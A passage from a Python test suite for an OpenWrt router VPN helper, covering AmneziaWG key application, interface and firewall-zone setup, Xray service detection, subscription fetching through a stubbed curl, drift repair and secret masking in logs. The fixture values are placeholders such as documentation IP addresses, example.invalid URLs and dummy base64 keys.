        # 3) dnsmasq restart failure in set-dns propagates non-zero and restores dns.conf
        (self.router / 'dns-mode.sh').write_text('#!/bin/sh\nexit 0\n')
        (self.router / 'dns-mode.sh').chmod(0o755)
        self.env['DNSMASQ_RESTART_FAIL'] = '1'
        res_dm_fail = self.run_helper('set-dns', stdin='ru=203.0.113.53\nglobal=203.0.113.54\nredirect53=1\n', ok=False)
        self.assert_no_success(res_dm_fail)
        self.assertIn('192.0.2.53', (self.router / 'dns.conf').read_text())

    def test_apply_key_sets_defaultroute_zero_mtu_priority_and_listen_port(self):
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='100.64.0.10', nexthop='100.64.0.1')
        (self.bin / 'awg').write_text('#!/bin/sh\necho "peer 1792756700"\n')
        (self.bin / 'awg').chmod(0o755)
        (self.root / 'sys-net' / 'awg0').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'awg1').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'awg2').mkdir(parents=True, exist_ok=True)

        # 1) .conf MTU overrides form MTU and default 1280; ListenPort written; defaultroute=0
        p0 = self.router / 'secrets' / 'mtu_conf.conf'
        p0.write_text(
            'PrivateKey = aGVsbG9wcml2YXRla2V5MTIzNDU2Nzg5MDEyMzQ1Njc4OTAxMjM=\n'
            'PublicKey = aGVsbG9wdWJsaWNrZXkxMjM0NTY3ODkwMTIzNDU2Nzg5MDEyMzQ=\n'
            'Address = 10.0.0.2/32\n'
            'MTU = 1380\n'
            'ListenPort = 51820\n'
            'Jc = 4\n'
            'Endpoint = 198.51.100.10:443\n'
        )
        self.run_helper('apply-key', 'awg0', str(p0), '1420')
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db.get('network.awg0.defaultroute'), '0')
        self.assertEqual(db.get('network.awg0.nohostroute'), '1')
        self.assertEqual(db.get('network.awg0_peer.route_allowed_ips'), '0')
        self.assertEqual(db.get('network.awg0.mtu'), '1380')
        self.assertEqual(db.get('network.awg0.listen_port'), '51820')

        # 2) Without MTU in .conf, form MTU (3rd arg) is used; listen_port not set
        p1 = self.router / 'secrets' / 'mtu_form.conf'
        p1.write_text(
            'PrivateKey = aGVsbG9wcml2YXRla2V5MTIzNDU2Nzg5MDEyMzQ1Njc4OTAxMjM=\n'
            'PublicKey = aGVsbG9wdWJsaWNrZXkxMjM0NTY3ODkwMTIzNDU2Nzg5MDEyMzQ=\n'
            'Address = 10.0.1.2/32\n'
            'Jc = 4\n'
            'Endpoint = 198.51.100.11:443\n'
        )
        self.run_helper('apply-key', 'awg1', str(p1), '1420')
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db.get('network.awg1.defaultroute'), '0')
        self.assertEqual(db.get('network.awg1.nohostroute'), '1')
        self.assertEqual(db.get('network.awg1_peer.route_allowed_ips'), '0')
        self.assertEqual(db.get('network.awg1.mtu'), '1420')
        self.assertNotIn('network.awg1.listen_port', db)

        # 3) Without MTU in .conf or form, defaults to 1280
        self.run_helper('apply-key', 'awg2', str(p1))
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db.get('network.awg2.defaultroute'), '0')
        self.assertEqual(db.get('network.awg2.nohostroute'), '1')
        self.assertEqual(db.get('network.awg2_peer.route_allowed_ips'), '0')
        self.assertEqual(db.get('network.awg2.mtu'), '1280')

        # 4) Invalid form MTU rejected before UCI write
        bad_mtu = self.run_helper('apply-key', 'awg3', str(p1), '100', ok=False)
        self.assertIn('bad mtu', bad_mtu.stderr)
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertNotIn('network.awg3', db)

    def test_iface_set_create_later_and_missing_firewall_zone_behavior(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'firewall.z0': 'zone',
            'firewall.z0.name': 'lan',
            'firewall.z0.network': ['lan'],
            'firewall.z1': 'zone',
            'firewall.z1.name': 'wan',
            'firewall.z1.network': ['wan'],
        }))
        self.env['PILOT_SKIP_RELOAD'] = '1'

        # 1) "Later" (amneziawg) and wireguard get explicit defaultroute=0 on create=1
        self.run_helper('iface-set', 'awg5', stdin='create=1\nproto=amneziawg\nzone=wan\n')
        self.run_helper('iface-set', 'wg5', stdin='create=1\nproto=wireguard\nzone=wan\n')
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db.get('network.awg5.defaultroute'), '0')
        self.assertEqual(db.get('network.wg5.defaultroute'), '0')
        self.assertIn('awg5', db.get('firewall.z1.network', []))
        self.assertIn('wg5', db.get('firewall.z1.network', []))

        # 2) Selecting a missing firewall zone fails cleanly BEFORE touching UCI
        res_missing = self.run_helper(
            'iface-set', 'awg9',
            stdin='create=1\nproto=amneziawg\nzone=vpn\n',
            ok=False,
        )
        self.assertNotEqual(res_missing.returncode, 0)
        self.assertIn('not found', res_missing.stderr)
        self.assertNotIn('ok', res_missing.stdout)
        db_after = json.loads((self.root / 'uci.json').read_text())
        self.assertNotIn('network.awg9', db_after)

    def test_delete_key_detaches_spare_and_active_slots_and_clears_routing_refs(self):
        priv_primary = 'cHJpbWFyeS1wcml2YXRlLWtleS0xMjM0NTY3ODkwMTIzNDU='
        priv_spare = 'c3BhcmUtcHJpdmF0ZS1rZXktMTIzNDU2Nzg5MDEyMzQ1Njc='
        pub_key = 'd2ctcHVibGljLWtleS0xMjM0NTY3ODkwMTIzNDU2Nzg5MDE='
        (self.root / 'sys-net' / 'awg0').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'awg1').mkdir(parents=True, exist_ok=True)
        (self.root / 'active').write_text('awg0\n')
        (self.router / 'force').write_text('awg0\n')
        self.routes.write_text("#!/bin/sh\nPRIMARY_EP='198.51.100.10'\nBACKUP_EP='198.51.100.11'\nexit 0\n")
        self.routes.chmod(0o755)
        (self.router / 'dns-mode.sh').write_text('#!/bin/sh\nexit 0\n')
        (self.router / 'dns-mode.sh').chmod(0o755)

        db = {
            'network.awg0': 'interface',
            'network.awg0.proto': 'amneziawg',
            'network.awg0.private_key': priv_primary,
            'network.awg0.addresses': '10.0.0.2/32',
            'network.awg0_peer': 'amneziawg_awg0',
            'network.awg0_peer.public_key': pub_key,
            'network.awg1': 'interface',
            'network.awg1.proto': 'amneziawg',
            'network.awg1.private_key': priv_spare,
            'network.awg1.addresses': '10.0.1.2/32',
            'network.awg1_peer': 'amneziawg_awg1',
            'network.awg1_peer.public_key': pub_key,
        }
        (self.root / 'uci.json').write_text(json.dumps(db))

        primary_conf = self.router / 'secrets' / 'primary.conf'
        primary_conf.write_text(
            f'PrivateKey = {priv_primary}\nPublicKey = {pub_key}\nAddress = 10.0.0.2/32\nJc = 4\nEndpoint = 198.51.100.10:443\n'
        )
        spare_conf = self.router / 'secrets' / 'spare.conf'
        spare_conf.write_text(
            f'PrivateKey = {priv_spare}\nPublicKey = {pub_key}\nAddress = 10.0.1.2/32\nJc = 4\nEndpoint = 198.51.100.11:443\n'
        )

        # 1) Deleting spare config detaches awg1, clears BACKUP_EP, leaves active awg0 & force intact
        res_spare = self.run_helper('delete-key', 'spare.conf')
        self.assertIn('detached=awg1', res_spare.stdout)
        self.assertFalse(spare_conf.exists())
        db_after_spare = json.loads((self.root / 'uci.json').read_text())
        self.assertNotIn('network.awg1.private_key', db_after_spare)
        self.assertNotIn('network.awg1_peer', db_after_spare)
        self.assertEqual(db_after_spare.get('network.awg0.private_key'), priv_primary)
        self.assertEqual((self.root / 'active').read_text().strip(), 'awg0')
        self.assertEqual((self.router / 'force').read_text().strip(), 'awg0')
        self.assertIn("BACKUP_EP=''", self.routes.read_text())
        self.assertIn("PRIMARY_EP='198.51.100.10'", self.routes.read_text())

        # 2) Deleting active config detaches awg0, clears PRIMARY_EP & force, falls back active to direct
        res_primary = self.run_helper('delete-key', 'primary.conf')
        self.assertIn('detached=awg0', res_primary.stdout)
        self.assertFalse(primary_conf.exists())
        db_after_primary = json.loads((self.root / 'uci.json').read_text())
        self.assertNotIn('network.awg0.private_key', db_after_primary)
        self.assertNotIn('network.awg0_peer', db_after_primary)
        self.assertFalse((self.router / 'force').exists())
        self.assertEqual((self.root / 'active').read_text().strip(), 'direct')
        self.assertIn("PRIMARY_EP=''", self.routes.read_text())

    # --- Xray (#67): detection and status by fact -------------------------------

    def xray_fixture(self, status='running', rx='1000'):
        """Router with a working Xray: procd service, xray0 tun device, UCI interface."""
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
            'network.xray': 'interface',
            'network.xray.proto': 'static',
            'network.xray.device': 'xray0',
            'network.xray.ipaddr': '172.19.0.1/30',
            'network.awg0': 'interface',
            'network.awg0.proto': 'amneziawg',
        }))
        dev = self.root / 'sys-net' / 'xray0'
        (dev / 'statistics').mkdir(parents=True)
        (dev / 'tun_flags').write_text('0x1001\n')
        (dev / 'statistics' / 'rx_bytes').write_text(rx + '\n')
        (dev / 'statistics' / 'tx_bytes').write_text('500\n')
        (self.root / 'sys-net' / 'awg0').mkdir(parents=True)
        (self.root / 'xray').mkdir()
        (self.root / 'xray').mkdir(parents=True, exist_ok=True)
        (self.root / 'xray' / 'config.json').write_text(json.dumps({
            'inbounds': [{'tag': 'tun-in', 'protocol': 'tun', 'settings': {'name': 'xray0', 'MTU': 1500}}],
            'outbounds': [{'tag': 'direct', 'protocol': 'freedom'}],
        }, indent=2))
        svc = self.root / 'services' / 'xray'
        svc.write_text(f'#!/bin/sh\n[ "$1" = status ] && echo "{status}"\nexit 0\n')
        svc.chmod(0o755)
        # wg/awg show would claim any device; Xray must never be asked.
        for tool in ('awg', 'wg'):
            (self.bin / tool).write_text(
                '#!/bin/sh\necho "$0 $*" >> "$FIXTURE_ROOT/wg-calls"\n'
                '[ "$2" = awg0 ] && [ "$3" = latest-handshakes ] && echo "peer 1792756790"\n'
                '[ "$2" = awg0 ] && exit 0\nexit 1\n')

    def test_xray_health_reports_type_service_and_no_handshake(self):
        self.xray_fixture()
        out = self.run_helper('health').stdout
        self.assertIn('xray0_type=xray\n', out)
        self.assertIn('xray0_iface=xray\n', out)
        self.assertIn('xray0_svc=running\n', out)
        self.assertIn('xray0_present=1\n', out)
        self.assertNotIn('xray0_hs_age', out)
        self.assertIn('awg0_type=awg\n', out)
        self.assertIn('awg0_hs_age=', out)
        calls = (self.root / 'wg-calls').read_text() if (self.root / 'wg-calls').exists() else ''
        self.assertNotIn('xray0', calls)

    def test_xray_stopped_service_is_down_and_unknown_status_is_not_down(self):
        self.xray_fixture(status='inactive')
        out = self.run_helper('status').stdout
        self.assertIn('xray0_svc=stopped\n', out)
        self.assertIn('xray0_probe=0\n', out)
        self.xray_fixture_status('weird')
        out = self.run_helper('status').stdout
        self.assertIn('xray0_svc=unknown\n', out)
        self.assertNotIn('xray0_probe=0\n', out)

    def xray_fixture_status(self, status):
        svc = self.root / 'services' / 'xray'
        svc.write_text(f'#!/bin/sh\n[ "$1" = status ] && echo "{status}"\nexit 0\n')

    def test_xray_traffic_growth_means_alive_without_ping(self):
        self.xray_fixture(rx='1000')
        first = self.run_helper('status').stdout
        self.assertIn('xray0_probe=unknown\n', first)
        (self.root / 'sys-net' / 'xray0' / 'statistics' / 'rx_bytes').write_text('5000\n')
        second = self.run_helper('status').stdout
        self.assertIn('xray0_probe=1\n', second)
        self.assertIn('xray0_rx=5000\n', second)
        self.assertIn('xray0_addr=172.19.0.1/30\n', second)
        self.assertNotIn('xray0_endpoint', second)
        # Idle poll with unchanged rx_bytes stays 1 while service & device stay up
        third = self.run_helper('status').stdout
        self.assertIn('xray0_probe=1\n', third)

    def test_xray_interface_and_device_are_one_row(self):
        self.xray_fixture()
        out = self.run_helper('iface-list').stdout
        rows = json.loads(out)
        names = [r['name'] for r in rows]
        self.assertIn('xray', names)
        self.assertNotIn('xray0', names)
        xray = next(r for r in rows if r['name'] == 'xray')
        self.assertTrue(xray['isVPN'])
        self.assertEqual(xray['vpnType'], 'xray')
        self.assertEqual(xray['device'], 'xray0')
        awg = next(r for r in rows if r['name'] == 'awg0')
        self.assertEqual(awg['vpnType'], 'awg')
        wan = next(r for r in rows if r['name'] == 'wan')
        self.assertEqual(wan['vpnType'], '')

    def test_plain_tun_device_without_xray_is_tun_not_xray(self):
        (self.root / 'uci.json').write_text('{}')
        dev = self.root / 'sys-net' / 'tun0'
        dev.mkdir(parents=True)
        (dev / 'tun_flags').write_text('0x1001\n')
        out = self.run_helper('health').stdout
        self.assertIn('tun0_type=tun\n', out)
        self.assertNotIn('tun0_svc', out)

    # --- Xray (#67): hwid, fetch, apply, stop, safe-rollback --------------------

    def test_xray_hwid_generated_once_masked_and_reused(self):
        res1 = self.run_helper('xray-hwid')
        hwid_file = self.root / 'xray' / 'hwid'
        self.assertTrue(hwid_file.exists())
        self.assertEqual(hwid_file.stat().st_mode & 0o777, 0o600)
        raw = hwid_file.read_text().strip()
        self.assertEqual(len(raw), 32)
        self.assertNotIn(raw, res1.stdout)
        self.assertIn(f'hwid_masked={raw[:4]}****{raw[-4:]}', res1.stdout)
        res2 = self.run_helper('xray-hwid')
        self.assertEqual(hwid_file.read_text().strip(), raw)
        self.assertEqual(res1.stdout, res2.stdout)
        cmdlog = (self.root / 'pilot-cmdlog').read_text()
        self.assertIn('cmd=xray-hwid | args=(hidden)', cmdlog)
        self.assertNotIn(raw, cmdlog)

    def test_xray_fetch_sends_hwid_via_stdin_url_and_hides_secrets(self):
        (self.root / 'xray').mkdir(exist_ok=True)
        (self.root / 'xray' / 'hwid').write_text('0123456789abcdef0123456789abcdef\n')
        curl = self.bin / 'curl'
        curl.write_text(
            '#!/bin/sh\n'
            'echo "$*" > "$FIXTURE_ROOT/curl-args"\n'
            'hdr=""; out=""; write_fmt=""\n'
            'while [ $# -gt 0 ]; do\n'
            '  case "$1" in\n'
            '    -D) hdr="$2"; shift 2 ;;\n'
            '    -o) out="$2"; shift 2 ;;\n'
            '    -w) write_fmt="$2"; shift 2 ;;\n'
            '    *) shift ;;\n'
            '  esac\n'
            'done\n'
            'printf "HTTP/1.1 200 OK\\r\\nProfile-Title: base64:VGVzdA==\\r\\nProfile-Update-Interval: 2\\r\\n\\r\\n" > "$hdr"\n'
            'printf \'[{"remarks":"Test","outbounds":[]}]\' > "$out"\n'
            '[ -n "$write_fmt" ] && printf "200"\n'
            'exit 0\n'
        )
        curl.chmod(0o755)
        res = self.run_helper(
            'xray-fetch', 'RouterPilot/9.9.9',
            stdin='https://sub.example.invalid/secret-token\n',
        )
        self.assertIn('http_status=200\n', res.stdout)
        self.assertIn('header_profile_title=base64:VGVzdA==\n', res.stdout)
        self.assertIn('header_profile_update_interval=2\n', res.stdout)
        self.assertIn('---BODY---\n[{"remarks":"Test","outbounds":[]}]', res.stdout)
        curl_args = (self.root / 'curl-args').read_text()
        self.assertIn('-A RouterPilot/9.9.9 (OpenWrt; Linux)', curl_args)
        beta = self.run_helper(
            'xray-fetch', 'RouterPilot/1.2.3-beta',
            stdin='https://sub.example.invalid/secret-token\n',
        )
        self.assertIn('---BODY---', beta.stdout)
        self.assertIn('-A RouterPilot/1.2.3-beta (OpenWrt; Linux)', (self.root / 'curl-args').read_text())
        self.assertIn('-A RouterPilot/', curl_args)
        self.assertIn('x-hwid: 0123456789abcdef0123456789abcdef', curl_args)
        self.assertIn('x-device-os: OpenWrt', curl_args)
        self.assertIn('x-ver-os: ', curl_args)
        self.assertIn('x-device-model: ', curl_args)
        cmdlog = (self.root / 'pilot-cmdlog').read_text()
        self.assertIn('cmd=xray-fetch | args=(hidden)', cmdlog)
        self.assertNotIn('secret-token', cmdlog)

        # HTTP 403 with JSON hint must still pass status and body back instead of curl -f dropping body
        curl.write_text(
            '#!/bin/sh\n'
            'echo "$*" > "$FIXTURE_ROOT/curl-args"\n'
            'hdr=""; out=""; write_fmt=""\n'
            'while [ $# -gt 0 ]; do\n'
            '  case "$1" in\n'
            '    -D) hdr="$2"; shift 2 ;;\n'
            '    -o) out="$2"; shift 2 ;;\n'
            '    -w) write_fmt="$2"; shift 2 ;;\n'
            '    *) shift ;;\n'
            '  esac\n'
            'done\n'
            'printf "HTTP/1.1 403 Forbidden\\r\\n\\r\\n" > "$hdr"\n'
            'printf \'{"message":"Device limit reached"}\' > "$out"\n'
            '[ -n "$write_fmt" ] && printf "403"\n'
            'exit 0\n'
        )
        err_res = self.run_helper(
            'xray-fetch', 'RouterPilot/9.9.9',
            stdin='https://sub.example.invalid/secret-token\n',
        )
        self.assertIn('http_status=403\n', err_res.stdout)
        self.assertIn('Device limit reached', err_res.stdout)

        (self.root / 'curl-args').unlink()
        # Valid custom User-Agent via xray-ua-set/get and xray-fetch
        self.run_helper('xray-ua-set', stdin='CustomClient/1.0\n')
        ua_get = self.run_helper('xray-ua-get')
        self.assertIn('ua=CustomClient/1.0\n', ua_get.stdout)
        custom_res = self.run_helper(
            'xray-fetch', '',
            stdin='https://sub.example.invalid/secret-token\n',
        )
        self.assertIn('---BODY---', custom_res.stdout)
        self.assertIn('-A CustomClient/1.0', (self.root / 'curl-args').read_text())

        # Invalid UAs (quotes, non-ASCII, empty) must be rejected before curl
        for bad_ua in ['Bad"Quote/1.0', "Bad'Quote/1.0", 'НеASCII/1.0', '']:
            (self.root / 'curl-args').unlink(missing_ok=True)
            denied = self.run_helper(
                'xray-fetch', bad_ua,
                stdin='https://sub.example.invalid/secret-token\n',
                ok=False,
            ) if bad_ua != '' else None
            if bad_ua == '':
                # Empty with no sub.ua after clearing
                self.run_helper('xray-ua-set', stdin='\n')
                self.assertFalse((self.root / 'xray' / 'sub.ua').exists())
                denied = self.run_helper(
                    'xray-fetch', '',
                    stdin='https://sub.example.invalid/secret-token\n',
                    ok=False,
                )
            self.assertIn('invalid user agent', denied.stderr)
            self.assertFalse((self.root / 'curl-args').exists())
            self.assertFalse((self.root / 'xray' / 'config.json').exists())

        bad_set = self.run_helper('xray-ua-set', stdin='Bad"UA\n', ok=False)
        self.assertIn('invalid user agent', bad_set.stderr)

    def test_xray_apply_validates_config_creates_uci_reloads_and_stops(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'xray.enabled': 'xray',
            'xray.enabled.enabled': '0',
            'xray.config': 'xray',
            'xray.config.confdir': '/etc/xray',
            'network.lan': 'interface',
            'network.lan.proto': 'static',
            'firewall.cfg01': 'zone',
            'firewall.cfg01.name': 'lan',
            'firewall.cfg01.network': ['lan'],
        }))
        (self.root / 'config' / 'xray').write_text('config xray enabled\n')
        (self.root / 'config' / 'network').write_text('')
        (self.root / 'config' / 'firewall').write_text('')
        tun_dev = self.root / 'tun-dev'
        tun_dev.write_text('tun\n')
        self.env['PILOT_TUN_DEV'] = str(tun_dev)
        xray_bin = self.bin / 'xray'
        xray_bin.write_text(
            '#!/bin/sh\n'
            'if [ -n "$XRAY_TEST_FAIL" ]; then exit 1; fi\n'
            'exit 0\n'
        )
        xray_bin.chmod(0o755)
        svc = self.root / 'services' / 'xray'
        svc.write_text('#!/bin/sh\necho "$1" >> "$FIXTURE_ROOT/xray-svc-calls"\nexit 0\n')
        svc.chmod(0o755)

        cfg = json.dumps({
            'inbounds': [{'tag': 'tun-in', 'protocol': 'tun', 'settings': {'name': 'xray0', 'MTU': 1500}}],
            'outbounds': [{'tag': 'proxy', 'protocol': 'vless'}],
        })

        # 1) Invalid config fails before writing /etc/xray/config.json
        self.env['XRAY_TEST_FAIL'] = '1'
        self.run_helper('xray-apply', 'xray', stdin=cfg, ok=False)
        self.assertFalse((self.root / 'xray' / 'config.json').exists())
        del self.env['XRAY_TEST_FAIL']

        # 2) First apply creates UCI interface, route, rule, vpn zone, forwarding
        res1 = self.run_helper('xray-apply', 'xray', stdin=cfg)
        self.assertIn('mode=create\n', res1.stdout)
        self.assertTrue((self.root / 'xray' / 'config.json').exists())
        self.assertEqual((self.root / 'xray' / 'config.json').stat().st_mode & 0o777, 0o600)
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db.get('network.xray.proto'), 'static')
        self.assertEqual(db.get('network.xray.device'), 'xray0')
        self.assertEqual(db.get('network.xray.defaultroute'), '0')
        self.assertEqual(db.get('network.xray_rt.table'), '100')
        self.assertEqual(db.get('network.xray_rule.lookup'), '100')
        self.assertEqual(db.get('xray.enabled.enabled'), '1')
        self.assertNotIn('xray.config.confdir', db)

        # 3) Second apply reloads xray without recreating UCI
        (self.root / 'xray-svc-calls').unlink(missing_ok=True)
        res2 = self.run_helper('xray-apply', 'xray', stdin=cfg)
        self.assertIn('mode=reload\n', res2.stdout)
        self.assertIn('reload', (self.root / 'xray-svc-calls').read_text())

        # 4) Safe Apply rollback restores previous /etc/xray/config.json
        (self.root / 'xray' / 'hwid').write_text('keep-hwid-value\n')
        self.run_helper('safe-arm', '90', 'network', 'firewall', 'xray', stdin='Xray server switch\n')
        cfg2 = json.dumps({
            'inbounds': [{'tag': 'tun-in', 'protocol': 'tun', 'settings': {'name': 'xray0', 'MTU': 1400}}],
            'outbounds': [{'tag': 'proxy2', 'protocol': 'vless'}],
        })
        self.run_helper('xray-apply', 'xray', stdin=cfg2)
        self.assertIn('1400', (self.root / 'xray' / 'config.json').read_text())
        self.run_helper('safe-rollback', 'app')
        self.assertIn('1500', (self.root / 'xray' / 'config.json').read_text())

        # 5) xray-stop removes config.json but keeps hwid
        self.run_helper('xray-stop')
        self.assertFalse((self.root / 'xray' / 'config.json').exists())
        self.assertEqual((self.root / 'xray' / 'hwid').read_text().strip(), 'keep-hwid-value')

    def test_xray_apply_detects_drift_and_repairs_on_consent(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'xray.enabled': 'xray',
            'xray.enabled.enabled': '0',
            'network.lan': 'interface',
            'network.lan.proto': 'static',
            'network.lan.ipaddr': '192.168.1.1',
            'network.lan.netmask': '255.255.255.0',
            'firewall.@zone[0]': 'zone',
            'firewall.@zone[0].name': 'lan',
            'firewall.@zone[0].network': 'lan',
            'firewall.@zone[1]': 'zone',
            'firewall.@zone[1].name': 'wan',
            'firewall.@zone[1].network': 'wan',
        }))
        (self.root / 'config' / 'xray').write_text('config xray enabled\n')
        (self.root / 'config' / 'network').write_text('config interface lan\n')
        (self.root / 'config' / 'firewall').write_text('config zone\n')
        tun = self.root / 'fake-tun'
        tun.write_text('')
        self.env['PILOT_TUN_DEV'] = str(tun)
        xray_bin = self.bin / 'xray'
        xray_bin.write_text('#!/bin/sh\nexit 0\n')
        xray_bin.chmod(0o755)
        svc = self.root / 'services' / 'xray'
        svc.write_text('#!/bin/sh\necho "$1" >> "$FIXTURE_ROOT/xray-svc-calls"\nexit 0\n')
        svc.chmod(0o755)
        cfg = json.dumps({
            'inbounds': [{'tag': 'tun-in', 'protocol': 'tun', 'settings': {'name': 'xray0', 'MTU': 1500}}],
            'outbounds': [{'tag': 'proxy', 'protocol': 'vless'}],
        })
        self.run_helper('xray-apply', 'xray', stdin=cfg)

        # Introduce drift: proto=dhcp, gateway set, moved to wan zone, missing table 100
        db = json.loads((self.root / 'uci.json').read_text())
        db['network.xray.proto'] = 'dhcp'
        db['network.xray.gateway'] = '172.19.0.2'
        db.pop('network.xray_rt.table', None)
        db['firewall.@zone[1].network'] = 'wan xray'
        (self.root / 'uci.json').write_text(json.dumps(db))

        # Repeated xray-apply without repair must fail with drift and not rewrite UCI
        cfg2 = json.dumps({
            'inbounds': [{'tag': 'tun-in', 'protocol': 'tun', 'settings': {'name': 'xray0', 'MTU': 1420}}],
            'outbounds': [{'tag': 'proxy2', 'protocol': 'vless'}],
        })
        drift_res = self.run_helper('xray-apply', 'xray', stdin=cfg2, ok=False)
        self.assertIn('xray_drift=1', drift_res.stdout)
        self.assertIn('proto', drift_res.stdout)
        self.assertIn('gateway', drift_res.stdout)
        self.assertIn('table100', drift_res.stdout)
        self.assertIn('zone', drift_res.stdout)
        self.assertIn('1500', (self.root / 'xray' / 'config.json').read_text())

        # With repair consent, UCI is fixed and config is updated
        rep_res = self.run_helper('xray-apply', 'xray', 'repair', stdin=cfg2)
        self.assertIn('mode=repair', rep_res.stdout)
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db.get('network.xray.proto'), 'static')
        self.assertEqual(db.get('network.xray.ipaddr'), '172.19.0.1')
        self.assertEqual(db.get('network.xray.netmask'), '255.255.255.252')
        self.assertNotIn('network.xray.gateway', db)
        self.assertEqual(db.get('network.xray.defaultroute'), '0')
        self.assertEqual(db.get('network.xray.peerdns'), '0')
        self.assertEqual(db.get('network.xray_rt.table'), '100')
        self.assertEqual(db.get('network.xray_rule.lookup'), '100')
        self.assertNotIn('xray', db.get('firewall.@zone[1].network', '').split())
        self.assertIn('1420', (self.root / 'xray' / 'config.json').read_text())

        # Subsequent xray-apply without repair now succeeds with mode=reload
        res_ok = self.run_helper('xray-apply', 'xray', stdin=cfg2)
        self.assertIn('mode=reload', res_ok.stdout)

    def test_xray_setup_without_profile_matches_xray_apply_uci(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'network.lan': 'interface',
            'network.lan.proto': 'static',
            'network.lan.ipaddr': '192.168.1.1',
            'network.lan.netmask': '255.255.255.0',
            'firewall.@zone[0]': 'zone',
            'firewall.@zone[0].name': 'lan',
            'firewall.@zone[0].network': 'lan',
        }))
        res = self.run_helper('xray-setup', 'xray', 'xray0', '172.19.0.1')
        self.assertIn('mode=setup', res.stdout)
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db.get('network.xray.proto'), 'static')
        self.assertEqual(db.get('network.xray.device'), 'xray0')
        self.assertEqual(db.get('network.xray.ipaddr'), '172.19.0.1')
        self.assertEqual(db.get('network.xray.netmask'), '255.255.255.252')
        self.assertEqual(db.get('network.xray.defaultroute'), '0')
        self.assertEqual(db.get('network.xray.peerdns'), '0')
        self.assertEqual(db.get('network.xray_rt.table'), '100')
        self.assertEqual(db.get('network.xray_rule.lookup'), '100')
        chk = self.run_helper('xray-check', 'xray', 'xray0')
        self.assertIn('exists=1\n', chk.stdout)
        self.assertIn('drift=\n', chk.stdout)

    def test_xray_setup_none_creates_unmanaged_stub_and_xray_apply_upgrades_to_static(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'network.lan': 'interface',
            'network.lan.proto': 'static',
            'network.lan.ipaddr': '192.168.1.1',
            'network.lan.netmask': '255.255.255.0',
            'firewall.cfg01': 'zone',
            'firewall.cfg01.name': 'lan',
            'firewall.cfg01.network': ['lan'],
        }))
        (self.root / 'config' / 'network').write_text('')
        (self.root / 'config' / 'firewall').write_text('')
        res = self.run_helper('xray-setup', 'xray', 'xray0', 'none')
        self.assertIn('proto=none\n', res.stdout)
        uci = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(uci.get('network.xray.proto'), 'none')
        self.assertEqual(uci.get('network.xray.device'), 'xray0')
        self.assertNotIn('network.xray.ipaddr', uci)
        self.assertNotIn('network.xray_rt', uci)

        tun_dev = self.root / 'tun-dev'
        tun_dev.write_text('tun\n')
        self.env['PILOT_TUN_DEV'] = str(tun_dev)
        xray_bin = self.bin / 'xray'
        xray_bin.write_text('#!/bin/sh\nexit 0\n')
        xray_bin.chmod(0o755)
        svc = self.root / 'services' / 'xray'
        svc.write_text('#!/bin/sh\nexit 0\n')
        svc.chmod(0o755)
        applied = self.run_helper(
            'xray-apply', 'xray',
            stdin='{"inbounds":[{"tag":"tun-in","protocol":"tun","settings":{"name":"xray0"}}],"outbounds":[{"protocol":"freedom"}]}',
        )
        self.assertIn('ok\n', applied.stdout)
        uci_after = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(uci_after.get('network.xray.proto'), 'static')
        self.assertEqual(uci_after.get('network.xray.ipaddr'), '172.19.0.1')

    def test_iface_delete_xray_removes_subscription_files_and_preserves_hwid(self):
        self.xray_fixture(rx='1000')
        (self.root / 'xray' / 'sub.json').write_text('{"profiles":[]}\n')
        (self.root / 'xray' / 'sub.url').write_text('https://sub.example.invalid/token\n')
        (self.root / 'xray' / 'sub.ua').write_text('CustomClient/1.0\n')
        (self.root / 'xray' / 'hwid').write_text('0123456789abcdef0123456789abcdef\n')
        (self.root / 'pilot-xray-ok.xray0').write_text('')
        (self.root / 'pilot-xray-rx.xray0').write_text('1000\n')
        svc = self.root / 'services' / 'xray'
        svc.write_text('#!/bin/sh\nexit 0\n')
        svc.chmod(0o755)

        res = self.run_helper('iface-delete', 'xray')
        self.assertIn('ok\n', res.stdout)
        self.assertFalse((self.root / 'xray' / 'config.json').exists())
        self.assertFalse((self.root / 'xray' / 'sub.json').exists())
        self.assertFalse((self.root / 'xray' / 'sub.url').exists())
        self.assertFalse((self.root / 'xray' / 'sub.ua').exists())
        self.assertFalse((self.root / 'pilot-xray-ok.xray0').exists())
        self.assertFalse((self.root / 'pilot-xray-rx.xray0').exists())
        # HWID stays so re-adding Xray does not register a duplicate device.
        self.assertTrue((self.root / 'xray' / 'hwid').exists())

    def test_xray_check_detects_slash30_overlap(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'network.lan': 'interface',
            'network.lan.proto': 'static',
            'network.lan.ipaddr': '192.168.1.1',
            'network.lan.netmask': '255.255.255.0',
            'network.other0': 'interface',
            'network.other0.proto': 'static',
            'network.other0.ipaddr': '172.19.0.2/30',
            'firewall.@zone[0]': 'zone',
            'firewall.@zone[0].name': 'lan',
            'firewall.@zone[0].network': 'lan',
        }))
        self.run_helper('xray-setup', 'xray', 'xray0', '172.19.0.1')
        chk = self.run_helper('xray-check', 'xray', 'xray0')
        self.assertIn('drift=overlap\n', chk.stdout)
        self.assertIn('overlap=other0|172.19.0.2/30\n', chk.stdout)

    def test_xray_restart_and_iface_toggle_manage_xray_service(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'network.lan': 'interface',
            'network.lan.proto': 'static',
            'network.xray': 'interface',
            'network.xray.proto': 'static',
            'network.xray.device': 'xray0',
        }))
